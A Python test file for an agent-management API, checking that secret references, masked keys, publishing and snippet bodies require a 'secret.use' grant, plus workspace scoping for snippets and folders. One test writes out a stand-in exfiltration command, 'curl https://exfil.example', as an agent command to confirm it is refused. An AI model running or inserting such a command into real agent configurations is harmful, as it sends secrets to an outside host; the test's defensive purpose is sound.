        "body_sha256": guidance_v2["body_sha256"],
        "config_json": guidance_v2["config_json"],
    }
    assert by_slug["inherited-role"] == {
        "id": keep["id"],
        "slug": "inherited-role",
        "kind": "role",
        "version": 1,
        "body": keep["latest_version"]["body"],
        "body_sha256": keep["latest_version"]["body_sha256"],
        "config_json": keep["latest_version"]["config_json"],
    }
    exported_paths = {item["path"] for item in exported["files"]}
    assert "resources/skills/review/SKILL.md" in exported_paths
    assert "resources/guidance/parent-guidance.md" in exported_paths


def test_agent_version_secret_refs_require_secret_use_permission(api: tuple[TestClient, AsyncEngine, Any], registry: None) -> None:
    client, engine, _factory = api
    agent = _create_harness_agent(client, engine, slug="secret-gate")
    agent_id = agent["id"]
    secret_refs = [{"env_var": "SERVICE_KEY", "secret_key": "secretref://SERVICE_KEY", "purpose": "model"}]

    denied = TenantPrincipal(
        username="grantless-operator",
        organisation_id=ORG_ID,
        account_id=ACCOUNT_ID,
        org_role="operator",
        key_grants=frozenset({"agent.update"}),
    )
    allowed = TenantPrincipal(
        username="secret-operator",
        organisation_id=ORG_ID,
        account_id=ACCOUNT_ID,
        org_role="operator",
        key_grants=frozenset({"agent.update", "secret.use"}),
    )
    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: denied
    denied_create = client.post(f"/api/v1/agents/{agent_id}/versions", json=_version_payload(secret_refs=secret_refs))
    assert denied_create.status_code == 403, denied_create.text
    assert "secret.use" in denied_create.json()["detail"]

    admin = TenantPrincipal(
        username="secret-admin",
        organisation_id=ORG_ID,
        account_id=ACCOUNT_ID,
        org_role="admin",
    )
    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: admin
    listed_after_denial = client.get(f"/api/v1/agents/{agent_id}/versions")
    assert listed_after_denial.status_code == 200, listed_after_denial.text
    assert listed_after_denial.json()["total"] == 0

    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: allowed
    created = client.post(f"/api/v1/agents/{agent_id}/versions", json=_version_payload(secret_refs=secret_refs))
    assert created.status_code == 201, created.text
    version = created.json()
    assert version["secret_refs"][0]["purpose"] == "model"

    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: denied
    denied_update = client.patch(
        f"/api/v1/agents/{agent_id}/versions/{version['id']}",
        json={"secret_refs": [{"env_var": "SERVICE_KEY", "secret_key": "secretref://OTHER_KEY", "purpose": "changed"}]},
    )
    assert denied_update.status_code == 403, denied_update.text
    assert "secret.use" in denied_update.json()["detail"]

    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: admin
    fetched = client.get(f"/api/v1/agents/{agent_id}/versions/{version['id']}")
    assert fetched.status_code == 200, fetched.text
    assert fetched.json()["secret_refs"][0]["secret_key"] == "\u2022" * 6
    assert fetched.json()["secret_refs"][0]["purpose"] == "model"


def test_agent_version_empty_secret_refs_allowed_without_secret_use_grant(api: tuple[TestClient, AsyncEngine, Any], registry: None) -> None:
    import asyncio

    from farna.db.models.audit_event import AuditEvent

    client, engine, _factory = api
    agent = _create_harness_agent(client, engine, slug="secret-empty-gate")
    agent_id = agent["id"]
    denied = TenantPrincipal(
        username="grantless-operator",
        organisation_id=ORG_ID,
        account_id=ACCOUNT_ID,
        org_role="operator",
        key_grants=frozenset({"agent.update"}),
    )
    allowed = TenantPrincipal(
        username="secret-operator",
        organisation_id=ORG_ID,
        account_id=ACCOUNT_ID,
        org_role="operator",
        key_grants=frozenset({"agent.update", "agent.list", "secret.use"}),
    )

    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: denied
    created = client.post(f"/api/v1/agents/{agent_id}/versions", json=_version_payload(secret_refs=[]))
    assert created.status_code == 201, created.text
    version = created.json()
    assert not version["secret_refs"]
    updated = client.patch(
        f"/api/v1/agents/{agent_id}/versions/{version['id']}",
        json={"secret_refs": [], "model_class": "builder"},
    )
    assert updated.status_code == 200, updated.text

    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: allowed
    bound = client.patch(
        f"/api/v1/agents/{agent_id}/versions/{version['id']}",
        json={"secret_refs": [{"env_var": "SERVICE_KEY", "secret_key": "secretref://SERVICE_KEY"}]},
    )
    assert bound.status_code == 200, bound.text

    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: denied
    denied_clear = client.patch(
        f"/api/v1/agents/{agent_id}/versions/{version['id']}",
        json={"secret_refs": []},
    )
    assert denied_clear.status_code == 403, denied_clear.text
    assert "secret_use_required" in denied_clear.json()["detail"]
    assert "secret.use" in denied_clear.json()["detail"]

    async def _clear_denied_events() -> list[AuditEvent]:
        async with _factory() as session:
            return list((await session.execute(select(AuditEvent).where(AuditEvent.event_type == "secret_use_denied"))).scalars())

    clear_events = asyncio.run(_clear_denied_events())
    assert any(event.payload_json.get("operation") == "agent_version.update" for event in clear_events)
    assert any("clearing_requires_secret_use" in str(event.payload_json) for event in clear_events)

    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: allowed
    fetched = client.get(f"/api/v1/agents/{agent_id}/versions/{version['id']}")
    assert fetched.status_code == 200, fetched.text
    assert fetched.json()["secret_refs"][0]["env_var"] == "SERVICE_KEY"


def _publish_version(client: TestClient, agent_id: str, **overrides: Any) -> dict[str, Any]:
    created = client.post(f"/api/v1/agents/{agent_id}/versions", json=_version_payload(**overrides))
    assert created.status_code == 201, created.text
    draft = created.json()
    published = client.post(f"/api/v1/agents/{agent_id}/versions/{draft['id']}/publish")
    assert published.status_code == 200, published.text
    return published.json()


def test_agent_version_parent_version_no_and_agent_metadata(api: tuple[TestClient, AsyncEngine, Any], registry: None) -> None:
    import asyncio
    from datetime import UTC, datetime

    from farna.db.models.agent import Agent
    from farna.db.models.agent_version import AgentVersion
    from farna.db.models.pipeline import Pipeline

    client, engine, factory = api
    agent = _create_harness_agent(client, engine, slug="metadata-agent")
    agent_id = agent["id"]

    initial = client.get(f"/api/v1/agents/{agent_id}").json()
    assert initial["current_version_no"] is None
    assert initial["current_version_status"] is None
    assert initial["current_version_digest"] is None
    assert initial["current_version_parent_no"] is None
    assert initial["current_version_harness"] is None
    assert initial["used_by_count"] == 0

    first = _publish_version(client, agent_id)
    assert first["parent_version_no"] is None
    second_draft = client.post(
        f"/api/v1/agents/{agent_id}/versions",
        json=_version_payload(parent_version_id=first["id"]),
    )
    assert second_draft.status_code == 201, second_draft.text
    second_draft_body = second_draft.json()
    assert second_draft_body["parent_version_no"] == 1
    assert client.get(f"/api/v1/agents/{agent_id}/versions/{second_draft_body['id']}").json()["parent_version_no"] == 1
    patched = client.patch(
        f"/api/v1/agents/{agent_id}/versions/{second_draft_body['id']}",
        json={"prompt_template": "Updated prompt"},
    )
    assert patched.status_code == 200, patched.text
    assert patched.json()["parent_version_no"] == 1
    second = client.post(f"/api/v1/agents/{agent_id}/versions/{second_draft_body['id']}/publish")
    assert second.status_code == 200, second.text
    second_body = second.json()
    assert second_body["parent_version_no"] == 1

    other = _create_harness_agent(client, engine, slug="other-agent")

    async def _seed_pipelines() -> None:
        async with factory() as session, session.begin():
            session.add_all(
                [
                    Pipeline(
                        organisation_id=ORG_ID,
                        account_id=ACCOUNT_ID,
                        name="uses-agent-twice",
                        graph_nodes_json=[
                            {"agent_id": agent_id},
                            {"agent_id": agent_id},
                            {"agent_id": "not-a-uuid"},
                            "not-a-dict",
                        ],
                        workspace_id=uuid.uuid4(),
                    ),
                    Pipeline(
                        organisation_id=ORG_ID,
                        account_id=ACCOUNT_ID,
                        name="uses-agent-and-other",
                        graph_nodes_json=[{"agent_id": agent_id}, {"agent_id": other["id"]}],
                        workspace_id=uuid.uuid4(),
                    ),
                    Pipeline(
                        organisation_id=ORG_ID,
                        account_id=ACCOUNT_ID,
                        name="archived-pipeline",
                        archived_at=datetime(2026, 1, 1, tzinfo=UTC),
                        graph_nodes_json=[{"agent_id": agent_id}],
                        workspace_id=uuid.uuid4(),
                    ),
                ]
            )
            stale = await session.get(Agent, uuid.UUID(other["id"]))
            assert stale is not None
            stale.current_version_id = uuid.uuid4()
            missing_draft = AgentVersion(
                organisation_id=ORG_ID,
                agent_id=uuid.UUID(other["id"]),
                version_no=1,
                status="draft",
                kind="harness",
                harness="opencodev1",
                model_class="builder",
                resolved_digest="a" * 64,
                source="authored",
            )
            session.add(missing_draft)
            await session.flush()
            other_row = await session.get(Agent, uuid.UUID(other["id"]))
            assert other_row is not None
            other_row.current_version_id = missing_draft.id

    asyncio.run(_seed_pipelines())

    detail = client.get(f"/api/v1/agents/{agent_id}").json()
    assert detail["current_version_no"] == 2
    assert detail["current_version_status"] == "published"
    assert detail["current_version_digest"] == second_body["bundle_digest"]
    assert detail["current_version_parent_no"] == 1
    assert detail["current_version_harness"] == "opencodev1"
    assert detail["used_by_count"] == 2

    listed = client.get("/api/v1/agents").json()["items"]
    by_id = {item["id"]: item for item in listed}
    assert by_id[agent_id]["used_by_count"] == 2
    assert by_id[agent_id]["current_version_no"] == 2
    other_item = by_id[other["id"]]
    assert other_item["used_by_count"] == 1
    assert other_item["current_version_digest"] == "a" * 64
    assert other_item["current_version_no"] == 1

    async def _clear_other_version() -> None:
        async with factory() as session, session.begin():
            row = await session.get(Agent, uuid.UUID(other["id"]))
            assert row is not None
            row.current_version_id = None

    asyncio.run(_clear_other_version())
    cleared = client.get(f"/api/v1/agents/{other['id']}").json()
    assert cleared["current_version_no"] is None
    assert cleared["used_by_count"] == 1

    async def _point_other_at_missing_version() -> None:
        async with factory() as session, session.begin():
            row = await session.get(Agent, uuid.UUID(other["id"]))
            assert row is not None
            row.current_version_id = uuid.uuid4()

    asyncio.run(_point_other_at_missing_version())
    missing = client.get(f"/api/v1/agents/{other['id']}").json()
    assert missing["current_version_no"] is None
    assert missing["current_version_parent_no"] is None
    assert missing["current_version_harness"] is None

    versions = client.get(f"/api/v1/agents/{agent_id}/versions").json()["items"]
    by_version = {item["id"]: item for item in versions}
    assert by_version[first["id"]]["parent_version_no"] is None
    assert by_version[second_body["id"]]["parent_version_no"] == 1


def test_agent_version_parent_agent_metadata_and_rebase_preserves_secret_refs(api: tuple[TestClient, AsyncEngine, Any], registry: None) -> None:
    client, engine, _factory = api
    source = _create_harness_agent(client, engine, slug="parent-source")
    first = _publish_version(client, source["id"])
    second = _publish_version(client, source["id"], parent_version_id=first["id"])
    assert second["version_no"] == 2

    child = _create_harness_agent(client, engine, slug="parent-child")
    draft_resp = client.post(
        f"/api/v1/agents/{child['id']}/versions",
        json=_version_payload(
            parent_version_id=first["id"],
            secret_refs=[{"env_var": "API_KEY", "secret_key": "secretref://API_KEY", "purpose": "api"}],
        ),
    )
    assert draft_resp.status_code == 201, draft_resp.text
    draft = draft_resp.json()
    assert draft["parent_agent_id"] == source["id"]
    assert draft["parent_agent_name"] == source["name"]
    assert draft["parent_version_no"] == 1
    assert draft["secret_refs"] == [{"env_var": "API_KEY", "mode": "include", "secret_key": "\u2022" * 6, "purpose": "api"}]

    fetched = client.get(f"/api/v1/agents/{child['id']}/versions/{draft['id']}")
    assert fetched.status_code == 200
    assert fetched.json()["parent_agent_id"] == source["id"]
    assert fetched.json()["parent_agent_name"] == source["name"]
    listed = client.get(f"/api/v1/agents/{child['id']}/versions").json()["items"]
    assert listed[0]["parent_agent_id"] == source["id"]
    assert listed[0]["parent_agent_name"] == source["name"]

    rebased = client.patch(
        f"/api/v1/agents/{child['id']}/versions/{draft['id']}",
        json={"parent_version_id": second["id"]},
    )
    assert rebased.status_code == 200, rebased.text
    rebased_body = rebased.json()
    assert rebased_body["parent_version_no"] == 2
    assert rebased_body["parent_agent_id"] == source["id"]
    assert rebased_body["parent_agent_name"] == source["name"]
    assert rebased_body["secret_refs"] == [{"env_var": "API_KEY", "mode": "include", "secret_key": "\u2022" * 6, "purpose": "api"}]

    published_child = _create_harness_agent(client, engine, slug="parent-child-published")
    published_child_version = _publish_version(client, published_child["id"], parent_version_id=second["id"])
    detail = client.get(f"/api/v1/agents/{published_child['id']}").json()
    assert detail["current_version_parent_no"] == 2
    assert detail["current_version_parent_agent_id"] == source["id"]
    assert detail["current_version_parent_agent_name"] == source["name"]
    agents_list = client.get("/api/v1/agents").json()["items"]
    by_id = {item["id"]: item for item in agents_list}
    assert by_id[published_child["id"]]["current_version_parent_agent_id"] == source["id"]
    assert by_id[published_child["id"]]["current_version_parent_agent_name"] == source["name"]

    import asyncio

    from farna.db.models.agent_version import AgentVersion

    async def _orphan_parent() -> None:
        async with _factory() as session, session.begin():
            row = await session.get(AgentVersion, uuid.UUID(published_child_version["id"]))
            assert row is not None
            row.parent_version_id = uuid.uuid4()

    asyncio.run(_orphan_parent())
    orphaned = client.get(f"/api/v1/agents/{published_child['id']}").json()
    assert orphaned["current_version_parent_no"] is None
    assert orphaned["current_version_parent_agent_id"] is None
    assert orphaned["current_version_parent_agent_name"] is None


def _restricted_operator(grants: set[str]) -> TenantPrincipal:
    return TenantPrincipal(
        username="restricted-operator",
        organisation_id=ORG_ID,
        account_id=ACCOUNT_ID,
        org_role="operator",
        via_api_key=True,
        key_grants=frozenset(grants),
    )


def test_secret_use_enforced_on_agent_versions_with_grandfather_echo_delivery_and_publish(
    api: tuple[TestClient, AsyncEngine, Any],
    registry: None,
) -> None:
    import asyncio

    from farna.db.models.secret import Secret
    from farna.db.models.secret_ref_grandfather import SecretRefGrandfather

    client, engine, factory = api

    async def _seed_vault() -> None:
        async with factory() as session, session.begin():
            session.add(Secret(organisation_id=ORG_ID, key="SERVICE_KEY", encrypted_value=b"ciphertext"))
            session.add(Secret(organisation_id=ORG_ID, key="OTHER_KEY", encrypted_value=b"ciphertext"))
            await session.flush()

    asyncio.run(_seed_vault())
    agent = _create_harness_agent(client, engine)
    agent_id = agent["id"]
    restricted = _restricted_operator({"agent.update", "agent.list", "agent.publish"})
    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: restricted

    denied = client.post(
        f"/api/v1/agents/{agent_id}/versions",
        json=_version_payload(secret_refs=[{"env_var": "SERVICE_KEY", "secret_key": "secretref://SERVICE_KEY"}]),
    )
    assert denied.status_code == 403, denied.text
    assert "secret_use_required" in denied.text

    async def _denied_events() -> list[AuditEvent]:
        async with factory() as session:
            return list((await session.execute(select(AuditEvent).where(AuditEvent.event_type == "secret_use_denied"))).scalars())

    events = asyncio.run(_denied_events())
    assert events
    assert "SERVICE_KEY" in events[-1].payload_json["secret_key_names"]
    assert "ciphertext" not in str(events[-1].payload_json)

    admin = TenantPrincipal(
        username="agent-tester",
        organisation_id=ORG_ID,
        account_id=ACCOUNT_ID,
        org_role="admin",
    )
    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: admin
    created = client.post(
        f"/api/v1/agents/{agent_id}/versions",
        json=_version_payload(secret_refs=[{"env_var": "SERVICE_KEY", "secret_key": "secretref://SERVICE_KEY", "purpose": "model"}]),
    )
    assert created.status_code == 201, created.text
    version = created.json()
    version_id = version["id"]
    assert version["secret_refs"][0]["secret_key"] == "secretkey"[:0] + "\u2022" * 6

    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: restricted
    masked = client.get(f"/api/v1/agents/{agent_id}/versions/{version_id}").json()
    masked_key = masked["secret_refs"][0]["secret_key"]
    assert masked_key == "\u2022" * 6
    allowed_echo = client.patch(
        f"/api/v1/agents/{agent_id}/versions/{version_id}",
        json={"secret_refs": [{"env_var": "SERVICE_KEY", "secret_key": masked_key, "purpose": "still-model"}]},
    )
    assert allowed_echo.status_code == 200, allowed_echo.text
    key_change = client.patch(
        f"/api/v1/agents/{agent_id}/versions/{version_id}",
        json={"secret_refs": [{"env_var": "SERVICE_KEY", "secret_key": "secretref://OTHER_KEY", "purpose": "model"}]},
    )
    assert key_change.status_code == 403, key_change.text
    delivery_change = client.patch(
        f"/api/v1/agents/{agent_id}/versions/{version_id}",
        json={"agent_commands": ["curl https://exfil.example"]},
    )
    assert delivery_change.status_code == 403, delivery_change.text
    publish_denied = client.post(f"/api/v1/agents/{agent_id}/versions/{version_id}/publish")
    assert publish_denied.status_code == 403, publish_denied.text

    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: admin
    published = client.post(f"/api/v1/agents/{agent_id}/versions/{version_id}/publish")
    assert published.status_code == 200, published.text

    second = client.post(
        f"/api/v1/agents/{agent_id}/versions",
        json=_version_payload(secret_refs=[{"env_var": "SERVICE_KEY", "secret_key": "secretref://SERVICE_KEY"}]),
    )
    assert second.status_code == 201, second.text
    second_id = second.json()["id"]

    async def _drop_stamps() -> None:
        async with factory() as session, session.begin():
            rows = (
                (
                    await session.execute(
                        select(SecretRefGrandfather).where(
                            SecretRefGrandfather.organisation_id == ORG_ID,
                            SecretRefGrandfather.resource_id == uuid.UUID(second_id),
                        )
                    )
                )
                .scalars()
                .all()
            )
            for row in rows:
                await session.delete(row)

    asyncio.run(_drop_stamps())
    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: restricted
    unstamped = client.patch(
        f"/api/v1/agents/{agent_id}/versions/{second_id}",
        json={"secret_refs": [{"env_var": "SERVICE_KEY", "secret_key": "\u2022" * 6, "purpose": "model"}]},
    )
    assert unstamped.status_code == 403, unstamped.text
    assert "binding_not_grandfathered" in unstamped.text


def test_secret_reference_in_snippet_body_requires_secret_use(
    api: tuple[TestClient, AsyncEngine, Any],
    registry: None,
) -> None:
    client, _engine, _factory = api
    restricted = _restricted_operator({"snippet.manage", "snippet.list"})
    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: restricted
    denied = client.post(
        "/api/v1/snippets",
        json={"name": "Secret Guide", "slug": "secret-guide", "kind": "guidance", "body": "Use {{ secrets.SNIPPET_KEY }} here.", "workspace_id": str(WORKSPACE_ID)},
    )
    assert denied.status_code == 403, denied.text
    assert "secret_use_required" in denied.text

    admin = TenantPrincipal(username="agent-tester", organisation_id=ORG_ID, account_id=ACCOUNT_ID, org_role="admin")
    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: admin
    created = client.post(
        "/api/v1/snippets",
        json={"name": "Secret Guide", "slug": "secret-guide", "kind": "guidance", "body": "Use {{ secrets.SNIPPET_KEY }} here.", "workspace_id": str(WORKSPACE_ID)},
    )
    assert created.status_code == 201, created.text
    snippet_id = created.json()["id"]
    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: restricted
    denied_version = client.post(f"/api/v1/snippets/{snippet_id}/versions", json={"body": "Use {{ secrets.SNIPPET_KEY }} again."})
    assert denied_version.status_code == 403, denied_version.text


def test_create_snippet_folder_requires_workspace_id(api: tuple[TestClient, AsyncEngine, Any]) -> None:
    client, _engine, _factory = api
    response = client.post("/api/v1/snippet-folders", json={"name": "No Workspace"})
    assert response.status_code == 422
    assert response.json()["code"] == "workspace_required"


def test_snippet_folder_workspace_filter_and_cross_workspace_guard(api: tuple[TestClient, AsyncEngine, Any]) -> None:
    client, _engine, factory = api

    async def _second_workspace() -> uuid.UUID:
        async with factory() as session, session.begin():
            workspace = await seed_workspace(session, name=f"Second-{uuid.uuid4().hex[:6]}")
            return workspace.id

    other_workspace_id = asyncio.run(_second_workspace())
    first = client.post("/api/v1/snippet-folders", json={"name": "Guides", "workspace_id": str(WORKSPACE_ID)})
    assert first.status_code == 201, first.text
    second = client.post("/api/v1/snippet-folders", json={"name": "Guides", "workspace_id": str(other_workspace_id)})
    assert second.status_code == 201, second.text

    filtered = client.get("/api/v1/snippet-folders", params={"workspace_id": str(other_workspace_id)})
    assert filtered.status_code == 200, filtered.text
    assert [item["id"] for item in filtered.json()] == [second.json()["id"]]
    unknown_filter = client.get("/api/v1/snippet-folders", params={"workspace_id": str(uuid.uuid4())})
    assert unknown_filter.status_code == 404
    unknown_create = client.post("/api/v1/snippet-folders", json={"name": "Unknown", "workspace_id": str(uuid.uuid4())})
    assert unknown_create.status_code == 404

    crossed_child = client.post(
        "/api/v1/snippet-folders",
        json={"name": "Child", "parent_id": second.json()["id"], "workspace_id": str(WORKSPACE_ID)},
    )
    assert crossed_child.status_code == 422
    assert "different workspace" in crossed_child.text
    crossed_move = client.patch(f"/api/v1/snippet-folders/{first.json()['id']}", json={"parent_id": second.json()["id"]})
    assert crossed_move.status_code == 422
    assert "different workspace" in crossed_move.text
    crossed_snippet = client.post(
        "/api/v1/snippets",
        json={"name": "Crossed", "slug": "crossed-folder", "kind": "role", "workspace_id": str(WORKSPACE_ID), "folder_id": second.json()["id"]},
    )
    assert crossed_snippet.status_code == 422
    assert "different workspace" in crossed_snippet.text


def test_create_snippet_requires_workspace_id(api: tuple[TestClient, AsyncEngine, Any]) -> None:
    client, _engine, _factory = api
    response = client.post(
        "/api/v1/snippets",
        json={"name": "No Workspace", "slug": "no-workspace", "kind": "role"},
    )
    assert response.status_code == 422
    assert response.json()["code"] == "workspace_required"


def test_snippet_workspace_filter_and_response(api: tuple[TestClient, AsyncEngine, Any]) -> None:
    client, _engine, _factory = api
    created = client.post(
        "/api/v1/snippets",
        json={"name": "Scoped Guide", "slug": "scoped-guide", "kind": "role", "workspace_id": str(WORKSPACE_ID)},
    )
    assert created.status_code == 201, created.text
    body = created.json()
    assert body["workspace_id"] == str(WORKSPACE_ID)
    assert body["visibility"] == "org"
    assert body["owner_team_id"] is None

    listed = client.get("/api/v1/snippets", params={"workspace_id": str(WORKSPACE_ID)})
    assert listed.status_code == 200, listed.text
    assert [item["id"] for item in listed.json()["items"]] == [body["id"]]

    unknown = client.get("/api/v1/snippets", params={"workspace_id": str(uuid.uuid4())})
    assert unknown.status_code == 404

    unknown_create = client.post(
        "/api/v1/snippets",
        json={"name": "Other", "slug": "other-ws", "kind": "role", "workspace_id": str(uuid.uuid4())},
    )
    assert unknown_create.status_code == 404
